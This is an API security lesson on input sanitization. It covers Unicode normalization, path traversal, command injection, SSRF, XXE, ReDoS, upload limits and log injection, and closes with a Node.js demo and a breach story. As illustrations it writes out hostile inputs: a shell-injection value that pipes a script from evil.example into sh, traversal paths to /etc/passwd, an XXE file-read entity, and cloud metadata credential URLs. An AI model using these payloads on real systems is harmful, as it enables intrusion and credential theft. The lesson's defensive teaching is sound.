# Input Sanitization

*API Design › API Security*

Source: https://algorithmxlr8.io/api-design/input-sanitization

Every byte that reaches your API from outside is untrusted. That includes file names and URLs you are asked to fetch. The SQL Injection and XSS lessons each showed text turning into code in one place. **Input sanitization** is the habit behind both. You decide what each input may be and make it safe for the exact place it lands.

![Input is validated and normalized and stored as typed. Then HTML is encoded and SQL uses bound parameters and shells get argument arrays. Files get generated keys and fetches resolve then check and logs use JSON](../images/input-sanitization/overview.png)

*Shared checks at the door. Safety at each sink.*

This lesson covers the three jobs and Unicode and paths and shells and SSRF and XML and ReDoS and uploads and logs. A story from Bargarh shows one pasted link handing out cloud keys.

---

## 1. Understanding the Words

Keep these words apart in code reviews.

- **Validation:** Checking input against rules and rejecting what breaks them without changing the value.
- **Normalization:** Turning a value that can be written many ways into one canonical form.
- **Sanitization:** Making data harmless for one destination by encoding it or keeping it out of the code part.
- **Sink:** Where a value finally lands such as a page or query or shell or path or log.
- **Allow list:** A short list of what is accepted. All else is refused.

> 💡 **Think of It Like This**
> 
> Think about the pharmacy counter of a district hospital. The pharmacist refuses any slip without a doctor's stamp. She writes every brand as its salt name so three brands of one fever tablet all become paracetamol 650 mg.
> 
> Each medicine is then prepared for how it enters the body. Syrup is measured and a drip is mixed in saline and a slow release tablet is never crushed. Crushing every tablet at the counter would ruin those. The hospital stocks only medicines on its approved list.
> 
> **The stamp check is validation and salt names are normalization. Preparing each medicine for its route is sanitization at the sink. Crushing everything at the counter is sanitizing at the door. The approved list is an allow list.**

---

## 2. Three Jobs and Where Each Runs

Each job answers a different question at a different time.

| Job | Question | When It Runs |
|---|---|---|
| Normalization | What is the one form of this value? | At the door first |
| Validation | Is this value allowed at all? | At the door after normalizing |
| Sanitization | How is it made harmless here? | At each sink just before use |

Module 4 covered validation. The security point is order because a check before normalization can approve text that turns dangerous later.

A single middleware that strips bad characters from every field fails for three reasons.

- No character is bad everywhere. A quote breaks SQL and a newline forges a log line.
- Stripping damages real data such as the name D'Souza.
- New sinks arrive later such as a shell script that now reads an old field.

- **Sanitize at the Door**: One filter guesses every future use and misses new sinks.
- **Handle at Each Sink**: Store text as typed and let each sink use its own safe API.

> **Golden Rule**
> 
> Normalize and validate at the door. Make data safe at the sink for that sink only.

---

## 3. Allow Lists Beat Block Lists

A block list tries to name every bad input. An attacker needs one spelling you missed.

| Input | Block List | Bypass | Allow List |
|---|---|---|---|
| File path | Remove ../ | ....// becomes ../ | A key the server makes |
| Upload type | Refuse .exe and .php | .phtml or .pHp | PNG or JPEG or PDF by magic bytes |
| Username | Refuse angle brackets | Look alike and invisible letters | a to z and digits after NFKC |

A URL fetcher does need banned address ranges. Apply them to the parsed and resolved address and never to raw text.

---

## 4. Unicode Traps

Unicode can write the same text in more than one way and has many look alike letters. Each gap breaks identity checks.

![Five traps. Two ways to type an accent need NFC. Full width letters need NFKC. A Cyrillic a needs an ASCII allow list. Zero width spaces and the U+202E control must be refused](../images/input-sanitization/unicode.png)

*Same look and different code points.*

NFC joins a letter and its accent into one code point and keeps the meaning. NFKC also folds full width letters and ligatures into plain ones. Use NFKC for usernames and codes and NFC for free text.

No form turns a Cyrillic а into a Latin a. For usernames an ASCII allow list is the simple fix. Apps that accept every script compare skeletons from the UTS 39 confusables data.

```js
const HIDDEN = /[\u200B-\u200F\u202A-\u202E\u2060-\u2064\uFEFF]/u;

function canonicalUsername(raw) {
  const name = raw.normalize("NFKC").toLowerCase();
  if (HIDDEN.test(name)) throw new Error("invisible or direction character");
  if (!/^[a-z0-9_]{3,20}$/.test(name)) throw new Error("only a to z, 0 to 9 and _");
  return name;
}
```

Refuse U+202E in file names too. It reverses the text after it so a file ending in .exe can show as lab_report_exe.pdf.

---

## 5. Path Traversal Through File Names

Routes that take a file name from the request can climb out of their folder.

```js
app.get("/reports/:name", (req, res) => {
  res.sendFile(path.join("/srv/reports", req.params.name));
});
```

A request for `/reports/..%2F..%2Fetc%2Fpasswd` arrives decoded and sends the password file.

![A requested name joined onto the reports folder reaches the password file. A key made by the server keeps the bytes inside the folder and the typed name stays as display text](../images/input-sanitization/traversal.png)

*User text never becomes a path.*

- Generate the storage key yourself and keep the typed name only for display.
- Look files up by an id the caller may access.
- If a name is unavoidable resolve it and confirm it starts with the folder plus a slash. Without the slash `/srv/reports_old` passes.
- Run the same check on zip entries. That attack is called Zip Slip.

```js
const key = crypto.randomUUID() + ".pdf";
await fs.writeFile(path.join(UPLOAD_DIR, key), bytes);
await db.files.insertOne({ key, displayName: file.name.slice(0, 120), ownerId: user.id });
```

---

## 6. Command Injection When You Shell Out

Some APIs call tools such as ImageMagick or a PDF converter. A shell string built from input hands the shell your user's text.

```js
import { exec, execFile } from "node:child_process";

exec("pdftotext " + req.body.file + " out.txt");

execFile("pdftotext", ["-l", "5", storedPath, outPath], { timeout: 10000 });
```

With the first call a value like `a.pdf; curl evil.example/x.sh | sh` runs a second command. `execFile` and `spawn` start the program with no shell so pipes and semicolons stay plain text. Never pass `shell: true`. A value starting with a dash can still be read as an option so put `--` before user values where the tool allows it.

---

## 7. SSRF When Your API Fetches a URL

In server side request forgery or SSRF your server fetches a URL a user typed for import from link or webhooks or previews. From inside your network it can reach cloud metadata at `169.254.169.254` and admin panels and Redis on localhost.

![A URL needs http or https on port 80 or 443 and no private or loopback or link local address. The server connects to the checked address and rechecks every redirect](../images/input-sanitization/ssrf.png)

*Every hop passes the same gate.*

Block loopback and private and link local ranges in IPv4 and IPv6 including fd00:ec2::254 on AWS. Four rules make the gate hold.

1. **Parse first.** The URL parser turns 2852039166 and 0x7f.1 into addresses a raw string check never sees.
2. **Check all resolved addresses.** A public looking name can point at 10.20.0.15.
3. **Connect to the approved address.** Otherwise DNS rebinding passes your check with one answer and connects with another.
4. **Check each redirect.** Send every Location back through the gate with a limit of three hops.

```js
import dns from "node:dns";
import https from "node:https";

function guardedLookup(host, options, callback) {
  dns.lookup(host, { all: true }, (err, list) => {
    if (err) return callback(err);
    const bad = list.find((a) => isBlockedAddress(a.address));
    if (bad) return callback(new Error("blocked address " + bad.address));
    if (options.all) return callback(null, list);
    callback(null, list[0].address, list[0].family);
  });
}

https.get(url, { lookup: guardedLookup, timeout: 5000 }, onResponse);
```

The lookup hook makes Node.js connect to the address it approved. It skips the hook for URLs holding an IP so check those first.

Then limit the damage. On AWS require IMDSv2 so metadata needs a token from a PUT request. Run the fetcher with no cloud role and never echo the fetched body or raw error.

> **Golden Rule**
> 
> Treat every URL your server fetches as an attack on your own network until it passes the gate.

---

## 8. XML External Entities in Brief

XML can declare entities that pull in outside content while the parser runs.

```plaintext
<?xml version="1.0"?>
<!DOCTYPE lot [ <!ENTITY secret SYSTEM "file:///etc/passwd"> ]>
<lot><note>&secret;</note></lot>
```

If the API echoes the note it returns the password file. Point the entity at 169.254.169.254 and it becomes SSRF. Turn off DTDs and external entities or accept JSON only. Older Java and PHP and Python parsers had them on out of the box. The same setting stops the billion laughs memory bomb.

---

## 9. ReDoS From Patterns That Backtrack

Regex engines in Node.js and Java and Python backtrack. Nested or overlapping repeats can try exponentially many paths before failing.

On 25 digits followed by an x the pattern `^(\d+\s?)+$` tries about 33 million splits before saying no. Node.js runs regex on the main thread so every other request waits.

| Risky | Why | Safer |
|---|---|---|
| (\d+\s?)+ | Two repeats split the same digits | \d+(\s\d+)* |
| (a\|aa)+ | Two branches match the same text | a+ |
| .*.*=.* | Overlapping wildcards | [^=]*=.* |

- Cap input length before any regex runs.
- Use a linear time engine such as RE2 for patterns from users.
- Run a ReDoS checker in CI. One such WAF rule took Cloudflare down in July 2019.

---

## 10. Uploads and JSON Need Their Own Limits

The Content Types lesson built the magic byte check and the Data Serialization lesson covered prototype pollution.

| Input | Trap | Defence |
|---|---|---|
| Upload size | A 4 GB file fills the disk | Cap per route at the proxy and parser |
| Images | Hidden payloads and GPS metadata | Decode and encode again as a fresh PNG or JPEG |
| Documents | Harmful content inside a real PDF | Quarantine and scan with ClamAV |
| JSON numbers | 1e400 becomes Infinity and big ids lose digits | Range checks and ids as strings |
| Nesting and keys | Deep brackets and duplicate keys | Cap depth and reject duplicates |

---

## 11. Logging Untrusted Input Safely

Logs are a sink too. A newline inside a username forges a whole line.

```plaintext
10:42:05 WARN login failed user=ravi
10:42:07 INFO payout approved by=admin amount=900000
```

The payout line never happened yet a reader or a grep script would trust it.

- Write JSON logs so the encoder escapes newlines inside values.
- In text logs replace control characters and cap each value's length.
- Never log passwords or tokens and never render log text as HTML.

Log4Shell in 2021 went further. Log4j read `${jndi:ldap://...}` in a logged header and fetched and ran remote code.

---

## 12. A Real Story: The Lab Report Link That Opened the Cloud Account

Bargarh in western Odisha is called the rice bowl of the state and has more than 200 rice mills.

A startup there linked 240 mills with rice buyers. Founder Itishree Behera wanted a mill to list a lot in under a minute. So developer Satyajit Barik added an attach by link button that fetched a pasted report or photo into S3. If the file was not an image or PDF the error showed its first 300 characters.

In March a new mill account pasted `http://169.254.169.254/latest/meta-data/iam/security-credentials/`. The error showed the server role name. A second paste with that name showed a temporary key and secret and token.

GuardDuty flagged the keys being used outside AWS after 40 minutes. By then 2,300 KYC files were gone including GST certificates and cancelled cheques and Aadhaar copies of 610 mill owners.

![A pasted metadata URL is fetched inside the cloud and the error shows role keys. The keys are used outside for 40 minutes and 2,300 KYC files leak](../images/input-sanitization/story.png)

*A helpful error turned a fetch into stolen keys.*

Satyajit worked through the night and Itishree called every affected owner the next morning.

> 💡 **Step by Step**
> 
> - He revoked the role sessions and rotated every reachable key.
> - He required IMDSv2 with a hop limit of 1.
> - The fetcher allowed only https on port 443 and refused private and link local addresses after resolving. It connected only to the approved address and checked each redirect.
> - Errors became one short line. Downloads were capped at 10 MB and 10 seconds and judged by magic bytes.
> - The fetcher moved to a worker with no cloud role.
> - Report names joined into disk paths moved to generated keys.

Two months later an outside tester tried 64 SSRF payloads. Every one got the same short error.

---

## 13. Run Each Trap in Node.js

This demo runs five traps. Its DNS answers come from a fixed table and regex cost is a step counter so the output never changes.

The code needs Node.js 18 or newer and uses no packages.

```js
import path from "node:path";
import net from "node:net";
import { createHash } from "node:crypto";

const INVISIBLE = /[\u200B-\u200F\u202A-\u202E\u2060-\u2064\uFEFF]/u;
const HIDDEN = /[\u00C0-\u00FF\u0300-\u036F\u0400-\u04FF\u200B-\u200F\u202A-\u202E\u2060-\u2064\uFEFF]/u;
const esc = (s) => [...s].map((c) => (HIDDEN.test(c) ? `\\u${c.codePointAt(0).toString(16).toUpperCase().padStart(4, "0")}` : c)).join("");
const grouped = (n) => String(n).replace(/\B(?=(\d{3})+(?!\d))/g, ",");
const pad = (s, n) => String(s).padEnd(n);

console.log("1. Unicode traps");
const composed = "Caf\u00E9";
const decomposed = "Cafe\u0301";
console.log(`  ${esc(composed)} and ${esc(decomposed)} look the same: lengths ${composed.length} and ${decomposed.length}, equal ${composed === decomposed}`);
console.log(`  after NFC both are ${esc(composed.normalize("NFC"))}, equal ${composed.normalize("NFC") === decomposed.normalize("NFC")}`);
for (const raw of ["\uFF50\uFF41\uFF44\uFF44\uFF59", "o\uFB03ce", "\u2460\u2461"]) {
  console.log(`  NFKC turns ${esc(raw)} into ${raw.normalize("NFKC")}`);
}

const taken = new Set(["admin", "paddyking"]);
function claimUsername(raw) {
  const name = raw.normalize("NFKC").toLowerCase();
  if (INVISIBLE.test(name)) return "refused: invisible or direction character";
  if (!/^[a-z0-9_]{3,20}$/.test(name)) return "refused: only a to z, 0 to 9 and _";
  if (taken.has(name)) return `refused: ${name} is taken`;
  taken.add(name);
  return `saved as ${name}`;
}
const attempts = [
  ["plain capitals", "PaddyKing"],
  ["full width letters", "\uFF30\uFF41\uFF44\uFF44\uFF59\uFF2B\uFF49\uFF4E\uFF47"],
  ["Cyrillic a inside", "p\u0430ddyking"],
  ["zero width space", "admin\u200B"],
  ["a normal new name", "Rice_Mill_42"],
];
for (const [label, raw] of attempts) console.log(`  ${pad(label, 20)} ${pad(claimUsername(raw), 42)} ${esc(raw)}`);

const upload = "lab_report_\u202Efdp.exe";
console.log(`  file ${esc(upload)} shows as lab_report_exe.pdf but its real extension is ${path.extname(upload)}`);

console.log("\n2. Path traversal");
const ROOT = "/srv/reports";
const sneaky = "....//....//etc/passwd";
const stripped = sneaky.replaceAll("../", "");
console.log("  block list that strips ../ once");
console.log(`      ${sneaky} becomes ${stripped} and joins to ${path.posix.join(ROOT, stripped)}`);
const wide = "\uFF0E\uFF0E\uFF0F\uFF0E\uFF0E\uFF0Fetc/passwd";
console.log("  check first and normalize later");
console.log(`      ${wide} has ../ inside: ${wide.includes("../")}. After NFKC: ${wide.normalize("NFKC")}`);
console.log("  containment check on the resolved path");
console.log(`      ${pad("name", 24)} ${pad("resolved", 28)} ${pad("prefix", 8)} folder`);
for (const name of ["lot_118.pdf", "../../etc/passwd", "/etc/shadow", "../reports_old/kyc.pdf"]) {
  const full = path.posix.resolve(ROOT, name);
  const verdict = (ok) => (ok ? "allowed" : "refused");
  console.log(`      ${pad(name, 24)} ${pad(full, 28)} ${pad(verdict(full.startsWith(ROOT)), 8)} ${verdict(full.startsWith(ROOT + "/"))}`);
}
const bytes = Buffer.from("%PDF-1.7 lot 118 moisture 13.8");
const key = createHash("sha256").update(bytes).digest("hex").slice(0, 16);
console.log(`  safe pattern: bytes stored at ${ROOT}/${key}.pdf and "lot_118.pdf" kept only as a display name`);

console.log("\n3. SSRF address checks");
const FAKE_DNS = {
  "files.millcloud.example": ["203.0.113.40"],
  "reports.attacker.example": ["10.20.0.15"],
  "two.example": ["203.0.113.41", "127.0.0.1"],
  "metadata.google.internal": ["169.254.169.254"],
};
const V4_BLOCKS = [["0.0.0.0", 8], ["10.0.0.0", 8], ["100.64.0.0", 10], ["127.0.0.0", 8], ["169.254.0.0", 16], ["172.16.0.0", 12], ["192.168.0.0", 16], ["224.0.0.0", 3]];
const v4num = (ip) => ip.split(".").reduce((n, part) => n * 256 + Number(part), 0);
const blockedV4 = (ip) => V4_BLOCKS.some(([base, bits]) => Math.floor(v4num(ip) / 2 ** (32 - bits)) === Math.floor(v4num(base) / 2 ** (32 - bits)));
function blockedIp(ip) {
  if (net.isIPv4(ip)) return blockedV4(ip);
  const low = ip.toLowerCase();
  if (low === "::1" || low === "::") return true;
  const mapped = low.match(/^::ffff:([0-9a-f]{1,4}):([0-9a-f]{1,4})$/);
  if (mapped) {
    const [a, b] = [parseInt(mapped[1], 16), parseInt(mapped[2], 16)];
    return blockedV4(`${a >> 8}.${a & 255}.${b >> 8}.${b & 255}`);
  }
  return /^f[cd]/.test(low) || /^fe[89ab]/.test(low);
}
function checkUrl(raw) {
  let url;
  try {
    url = new URL(raw);
  } catch {
    return "refused: not a URL";
  }
  if (!["http:", "https:"].includes(url.protocol)) return `refused: scheme ${url.protocol}`;
  if (url.port && !["80", "443"].includes(url.port)) return `refused: port ${url.port}`;
  const host = url.hostname.replace(/^\[|\]$/g, "");
  const addrs = net.isIP(host) ? [host] : FAKE_DNS[host];
  if (!addrs) return "refused: name does not resolve";
  const bad = addrs.find(blockedIp);
  if (bad) return net.isIP(host) ? `refused: blocked address ${bad}` : `refused: ${host} resolves to ${bad}`;
  return `allowed: connect to ${addrs[0]}`;
}
const hostOf = (raw) => new URL(raw).hostname || "(none)";
const stringBlockList = (raw) => (["169.254", "localhost", "127.0.0.1", "10."].some((s) => raw.includes(s)) ? "refused" : "allowed");
const urls = [
  "https://files.millcloud.example/lot118.jpg",
  "http://169.254.169.254/latest/meta-data/",
  "http://2852039166/latest/meta-data/",
  "http://0x7f.1/admin",
  "http://[::ffff:7f00:1]/",
  "https://reports.attacker.example/lab.pdf",
  "https://two.example/a.png",
  "http://metadata.google.internal/computeMetadata/v1/",
  "file:///etc/passwd",
];
for (const raw of urls) {
  console.log(`  ${raw}`);
  console.log(`      parser host        ${hostOf(raw)}`);
  console.log(`      string block list  ${stringBlockList(raw)}`);
  console.log(`      parse and resolve  ${checkUrl(raw)}`);
}
const REDIRECTS = { "https://files.millcloud.example/r/9": "http://169.254.169.254/latest/meta-data/" };
console.log("  following redirects one hop at a time");
let next = "https://files.millcloud.example/r/9";
for (let hop = 0; next && hop <= 3; hop++) {
  const verdict = checkUrl(next);
  console.log(`      hop ${hop} ${next} -> ${verdict}`);
  next = verdict.startsWith("allowed") ? REDIRECTS[next] : null;
}

console.log("\n4. ReDoS step counter");
const digit = (c) => c >= "0" && c <= "9";
function nestedSteps(s) {
  let steps = 0;
  const rest = (i) => group(i) || i === s.length;
  function group(i) {
    let k = i;
    while (k < s.length && digit(s[k])) k++;
    for (let j = k; j > i; j--) {
      steps++;
      if (s[j] === " " && rest(j + 1)) return true;
      if (rest(j)) return true;
    }
    return false;
  }
  return { ok: group(0), steps };
}
function safeSteps(s) {
  let steps = 0;
  function tail(i) {
    if (s[i] === " ") {
      let k = i + 1;
      while (k < s.length && digit(s[k])) k++;
      for (let j = k; j > i + 1; j--) {
        steps++;
        if (tail(j)) return true;
      }
    }
    return i === s.length;
  }
  let k = 0;
  while (k < s.length && digit(s[k])) k++;
  for (let j = k; j > 0; j--) {
    steps++;
    if (tail(j)) return { ok: true, steps };
  }
  return { ok: false, steps };
}
const nested = /^(\d+\s?)+$/;
const safe = /^\d+(\s\d+)*$/;
console.log(`  ${pad("input", 20)} ${pad("nested (\\d+\\s?)+", 30)} safe \\d+(\\s\\d+)*`);
const cases = [["98765 43210", "98765 43210"], ...[10, 15, 20, 25].map((n) => [`${n} digits then x`, "9".repeat(n) + "x"])];
for (const [label, s] of cases) {
  const a = nestedSteps(s);
  const b = safeSteps(s);
  const fmt = (r) => `${r.ok ? "match" : "no match"} in ${grouped(r.steps)} steps`;
  console.log(`  ${pad(label, 20)} ${pad(fmt(a), 30)} ${fmt(b)}`);
}
const fifteen = "9".repeat(15) + "x";
console.log(`  real RegExp on 98765 43210: nested ${nested.test("98765 43210")} and safe ${safe.test("98765 43210")}`);
console.log(`  real RegExp on 15 digits then x: nested ${nested.test(fifteen)} and safe ${safe.test(fifteen)}`);

console.log("\n5. Logging untrusted input");
const userName = "ravi\n10:42:07 INFO payout approved by=admin amount=900000";
console.log("  plain text line");
console.log(`    10:42:05 WARN login failed user=${userName}`);
console.log("  JSON line");
console.log(`    ${JSON.stringify({ t: "10:42:05", level: "warn", msg: "login failed", user: userName })}`);
```

Save the file as input_sanitization.mjs and run `node input_sanitization.mjs` in a terminal.

```plaintext
1. Unicode traps
  Caf\u00E9 and Cafe\u0301 look the same: lengths 4 and 5, equal false
  after NFC both are Caf\u00E9, equal true
  NFKC turns ｐａｄｄｙ into paddy
  NFKC turns oﬃce into office
  NFKC turns ①② into 12
  plain capitals       refused: paddyking is taken                PaddyKing
  full width letters   refused: paddyking is taken                ＰａｄｄｙＫｉｎｇ
  Cyrillic a inside    refused: only a to z, 0 to 9 and _         p\u0430ddyking
  zero width space     refused: invisible or direction character  admin\u200B
  a normal new name    saved as rice_mill_42                      Rice_Mill_42
  file lab_report_\u202Efdp.exe shows as lab_report_exe.pdf but its real extension is .exe

2. Path traversal
  block list that strips ../ once
      ....//....//etc/passwd becomes ../../etc/passwd and joins to /etc/passwd
  check first and normalize later
      ．．／．．／etc/passwd has ../ inside: false. After NFKC: ../../etc/passwd
  containment check on the resolved path
      name                     resolved                     prefix   folder
      lot_118.pdf              /srv/reports/lot_118.pdf     allowed  allowed
      ../../etc/passwd         /etc/passwd                  refused  refused
      /etc/shadow              /etc/shadow                  refused  refused
      ../reports_old/kyc.pdf   /srv/reports_old/kyc.pdf     allowed  refused
  safe pattern: bytes stored at /srv/reports/66f9c0ac39cdc2d2.pdf and "lot_118.pdf" kept only as a display name

3. SSRF address checks
  https://files.millcloud.example/lot118.jpg
      parser host        files.millcloud.example
      string block list  allowed
      parse and resolve  allowed: connect to 203.0.113.40
  http://169.254.169.254/latest/meta-data/
      parser host        169.254.169.254
      string block list  refused
      parse and resolve  refused: blocked address 169.254.169.254
  http://2852039166/latest/meta-data/
      parser host        169.254.169.254
      string block list  allowed
      parse and resolve  refused: blocked address 169.254.169.254
  http://0x7f.1/admin
      parser host        127.0.0.1
      string block list  allowed
      parse and resolve  refused: blocked address 127.0.0.1
  http://[::ffff:7f00:1]/
      parser host        [::ffff:7f00:1]
      string block list  allowed
      parse and resolve  refused: blocked address ::ffff:7f00:1
  https://reports.attacker.example/lab.pdf
      parser host        reports.attacker.example
      string block list  allowed
      parse and resolve  refused: reports.attacker.example resolves to 10.20.0.15
  https://two.example/a.png
      parser host        two.example
      string block list  allowed
      parse and resolve  refused: two.example resolves to 127.0.0.1
  http://metadata.google.internal/computeMetadata/v1/
      parser host        metadata.google.internal
      string block list  allowed
      parse and resolve  refused: metadata.google.internal resolves to 169.254.169.254
  file:///etc/passwd
      parser host        (none)
      string block list  allowed
      parse and resolve  refused: scheme file:
  following redirects one hop at a time
      hop 0 https://files.millcloud.example/r/9 -> allowed: connect to 203.0.113.40
      hop 1 http://169.254.169.254/latest/meta-data/ -> refused: blocked address 169.254.169.254

4. ReDoS step counter
  input                nested (\d+\s?)+               safe \d+(\s\d+)*
  98765 43210          match in 2 steps               match in 2 steps
  10 digits then x     no match in 1,023 steps        no match in 10 steps
  15 digits then x     no match in 32,767 steps       no match in 15 steps
  20 digits then x     no match in 1,048,575 steps    no match in 20 steps
  25 digits then x     no match in 33,554,431 steps   no match in 25 steps
  real RegExp on 98765 43210: nested true and safe true
  real RegExp on 15 digits then x: nested false and safe false

5. Logging untrusted input
  plain text line
    10:42:05 WARN login failed user=ravi
10:42:07 INFO payout approved by=admin amount=900000
  JSON line
    {"t":"10:42:05","level":"warn","msg":"login failed","user":"ravi\n10:42:07 INFO payout approved by=admin amount=900000"}
```

Here is what each part of the code does.

1. **claimUsername.** Applies NFKC and lowercase and then the allow list.
2. **Part 2.** A block list and NFKC each create a traversal. Then resolved paths are checked with and without the trailing slash.
3. **checkUrl and blockedIp.** Parse the URL and check scheme and port. Then resolve from FAKE_DNS and refuse any blocked address.
4. **nestedSteps and safeSteps.** Walk each pattern like a backtracking engine and count attempts.
5. **Part 5.** Writes one username to a text log and a JSON log.

Notice that the string block list stopped one of eight bad URLs. Each extra digit doubles the nested pattern's work while the safe one adds one step. Only the folder check refused reports_old.

Try these changes yourself.

1. Add a host that resolves to 172.31.5.9 and confirm it is refused.
2. Point the redirect at a public host with a third hop to 127.0.0.1.
3. Put a Greek omicron inside a username and see which rule refuses it.

---

## 14. Common Mistakes

These come from treating input as one thing with one cleaning step.

- One sanitize function at the door for every field.
- Block lists of bad strings for paths and URLs and file types.
- Joining user file names onto disk paths.
- Shell strings or `shell: true` in child process calls.
- Checking a host name and then connecting to whatever DNS returns.
- Following redirects unchecked or echoing fetched content.
- Nested regex repeats with no length cap.

---

## 15. Interview Questions

These come up when an interviewer asks how you handle untrusted input.

| Question | Short Answer |
|---|---|
| Validation versus sanitization? | Validation rejects bad values. Sanitization makes accepted data harmless for one destination. |
| Why not sanitize once at the door? | Each sink fears different characters so one filter breaks data and misses new sinks. |
| NFC or NFKC for usernames? | NFKC and then lowercase. Keep NFC for free text. |
| How do you stop path traversal? | Store files under server generated keys and never join user text into paths. |
| How do you prevent SSRF? | Allow web schemes and ports. Check all resolved addresses and redirects and connect to the approved address. |
| What is ReDoS? | Regex repeats that backtrack exponentially on crafted input and block the event loop. |
| How do you run a command line tool safely? | Use execFile or spawn with an argument array and no shell. |

---

## 16. Quick Revision

Here is the whole lesson in a few lines.

- Normalize then validate at the door and sanitize at each sink.
- Prefer allow lists and apply block lists only to parsed values.
- Use NFKC for identifiers and refuse invisible and direction characters.
- Never join user text into paths or shell strings.
- Parse and resolve fetched URLs and check every hop.
- Cap sizes and lengths and depth and log untrusted text as JSON.

The next lesson **OWASP API Security Top 10** puts these attacks beside the other risks that most often break real APIs.
